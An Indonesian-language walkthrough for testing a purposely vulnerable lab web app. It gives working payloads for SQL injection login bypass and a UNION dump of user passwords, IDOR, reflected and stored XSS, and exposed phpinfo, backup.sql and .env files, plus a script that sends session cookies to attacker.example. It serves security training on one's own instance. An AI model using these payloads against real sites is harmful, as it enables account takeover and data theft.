# Panduan Testing — Vulnerable Test Web App

> Target contoh di panduan ini: `http://202.10.42.132/`
> Ganti dengan IP/domain VPS Anda kalau beda.
>
> ⚠️ Hanya jalankan ini ke instance milik Anda sendiri.

---

## 1. SQL Injection — Authentication Bypass (`login.php`)

**Tujuan:** Login sebagai admin tanpa tahu password aslinya.

**Via browser:**
1. Buka `http://202.10.42.132/login.php`
2. Username: `admin' -- -`
3. Password: (isi bebas, misal `apasaja`)
4. Klik Login

**Hasil yang diharapkan:** Langsung masuk ke `dashboard.php` sebagai `admin`, tanpa tahu password aslinya (`admin123`).

**Via curl (buat yang suka command line):**
```bash
curl -i -c cookies.txt -X POST http://202.10.42.132/login.php \
  --data-urlencode "username=admin' -- -" \
  --data-urlencode "password=x"
```
Cari header `Location: dashboard.php` di respons → tanda berhasil.

**Kenapa bisa:** `login.php` menggabungkan input mentah ke query SQL (`WHERE username='$username' AND password='$password'`). Payload `admin' -- -` menutup string lebih awal lalu mengomentari sisa query (termasuk pengecekan password).

---

## 2. SQL Injection — UNION-based Data Extraction (`search.php`)

**Tujuan:** Mencuri semua username + password dari tabel `users` lewat fitur pencarian.

**Langkah 1 — cari jumlah kolom:**
```
http://202.10.42.132/search.php?q=zzz' ORDER BY 1-- -
http://202.10.42.132/search.php?q=zzz' ORDER BY 4-- -
http://202.10.42.132/search.php?q=zzz' ORDER BY 5-- -
```
Naikkan angkanya sampai muncul error "Unknown column" — itu tandanya jumlah kolom asli = angka sebelumnya. (Query ini sebenarnya 4 kolom: `id, nama, nik, tempat_lahir`.)

**Langkah 2 — dump tabel `users`:**
```
http://202.10.42.132/search.php?q=zzz' UNION SELECT id,username,password,role FROM users-- -
```

**Hasil yang diharapkan:** Tabel di halaman menampilkan semua username + password **plaintext** dari database (admin123, password1, qwerty123, dst).

**Via curl:**
```bash
curl -s -G "http://202.10.42.132/search.php" \
  --data-urlencode "q=zzz' UNION SELECT id,username,password,role FROM users-- -" \
  | grep -A1 "<td>"
```

---

## 3. IDOR — Insecure Direct Object Reference (`profile.php`)

**Tujuan:** Lihat data KTP dummy milik user lain, tanpa login dan tanpa izin apa pun.

```
http://202.10.42.132/profile.php?id=1
http://202.10.42.132/profile.php?id=2
http://202.10.42.132/profile.php?id=3
http://202.10.42.132/profile.php?id=4
http://202.10.42.132/profile.php?id=5
```

**Hasil yang diharapkan:** Setiap angka `id` menampilkan NIK, nama, alamat, tanggal lahir orang (dummy) yang berbeda — tanpa perlu login sama sekali, dan tidak ada pengecekan "ini punya siapa".

**Kenapa bisa:** Endpoint ini tidak memverifikasi apakah yang mengakses berhak melihat data dengan `id` tersebut — ini inti dari kerentanan IDOR/Broken Access Control.

---

## 4. Reflected XSS (`search.php`)

**Tujuan:** Jalankan JavaScript lewat parameter pencarian yang di-echo balik tanpa sanitasi.

```
http://202.10.42.132/search.php?q=<script>alert(document.domain)</script>
```

**Hasil yang diharapkan:** Muncul popup alert JavaScript di browser berisi nama domain — artinya kode JS dari URL berhasil dieksekusi oleh browser korban.

**Payload lain yang bisa dicoba:**
```
http://202.10.42.132/search.php?q=<img src=x onerror=alert('XSS')>
```

---

## 5. Stored XSS (`comment.php`)

**Tujuan:** Simpan payload JavaScript yang akan otomatis jalan setiap kali **siapa pun** membuka halaman buku tamu — ini lebih berbahaya dari reflected XSS karena korbannya tidak perlu klik link apa pun.

1. Buka `http://202.10.42.132/comment.php`
2. Nama: `Tester`
3. Pesan: `<script>alert('Stored XSS - ' + document.cookie)</script>`
4. Klik Kirim

**Hasil yang diharapkan:** Setiap kali halaman `comment.php` dibuka (oleh siapa saja, kapan saja), popup alert otomatis muncul menampilkan isi cookie session.

**Payload yang lebih "realistis" (tidak pakai alert, kirim cookie ke server lain):**
```html
<script>fetch('https://attacker.example/steal?c=' + document.cookie)</script>
```
(Jangan benar-benar jalankan ini kalau tidak ada server penerima, cuma contoh konsep.)

---

## 6. Security Misconfiguration — `phpinfo()` Exposed

```
http://202.10.42.132/phpinfo.php
```

**Hasil yang diharapkan:** Halaman panjang menampilkan seluruh konfigurasi PHP server: path absolut (`DOCUMENT_ROOT`), versi PHP, modul aktif, environment variable, dll.

**Yang perlu dicatat sebagai temuan:** path server, versi PHP, apakah ada modul berbahaya aktif (xdebug dll).

---

## 7. Security Misconfiguration — `backup.sql` Exposed

```
http://202.10.42.132/backup.sql
```

**Hasil yang diharapkan:** Browser men-download atau menampilkan file SQL dump berisi `CREATE TABLE` dan `INSERT INTO` — termasuk semua password plaintext user.

```bash
curl -s http://202.10.42.132/backup.sql
```

---

## 8. Security Misconfiguration — `.env` Exposed

```
http://202.10.42.132/.env
```

**Hasil yang diharapkan:** File teks berisi "secret" (API key dummy, password mail dummy) bisa diakses langsung lewat browser tanpa autentikasi apa pun.

---

## 9. Security Misconfiguration — Directory Listing

```
http://202.10.42.132/data/
```

**Hasil yang diharapkan:** Karena `Options +Indexes` aktif (lewat `.htaccess`, atau `autoindex on;` kalau pakai Nginx), folder tanpa `index.php` akan menampilkan daftar file di dalamnya — termasuk kemungkinan `app.sqlite` yang bisa langsung di-download.

```bash
curl -s http://202.10.42.132/data/
```

---

## 10. Security Misconfiguration — Verbose Error Messages

**Trigger lewat SQLi yang sengaja dirusak syntax-nya:**
```
http://202.10.42.132/search.php?q=zzz' AND 1=(SELECT COUNT(*) FROM nonexistent_table)-- -
```

**Hasil yang diharapkan:** Muncul fatal error PHP/SQL lengkap dengan path absolut server (`/var/www/vulnlab/search.php` dst.) — informasi ini seharusnya tidak pernah ditampilkan ke pengguna di production.

---

## 11. Insecure Password Storage (ditemukan lewat Temuan #2)

Setelah dump tabel `users` di langkah #2, perhatikan kolom `password` — nilainya **plaintext** (`admin123`, `password1`, dst), bukan hash (`bcrypt`/`argon2`). Ini kerentanan tersendiri: kalau database bocor (lewat SQLi, backup leak, atau cara lain), semua password user langsung bisa dipakai tanpa perlu di-crack dulu.

---

## Ringkasan Checklist

| # | Kerentanan | URL Test | Status |
|---|---|---|---|
| 1 | SQLi Auth Bypass | `/login.php` | ☐ |
| 2 | SQLi UNION | `/search.php?q=...` | ☐ |
| 3 | IDOR | `/profile.php?id=` | ☐ |
| 4 | Reflected XSS | `/search.php?q=<script>` | ☐ |
| 5 | Stored XSS | `/comment.php` | ☐ |
| 6 | phpinfo() exposed | `/phpinfo.php` | ☐ |
| 7 | backup.sql exposed | `/backup.sql` | ☐ |
| 8 | .env exposed | `/.env` | ☐ |
| 9 | Directory listing | `/data/` | ☐ |
| 10 | Verbose errors | `/search.php?q=...` | ☐ |
| 11 | Plaintext passwords | (via #2) | ☐ |

Centang satu-satu sambil ditest. Kalau ada yang tidak jalan sesuai ekspektasi, kirim saya screenshot/output-nya, nanti saya bantu debug.
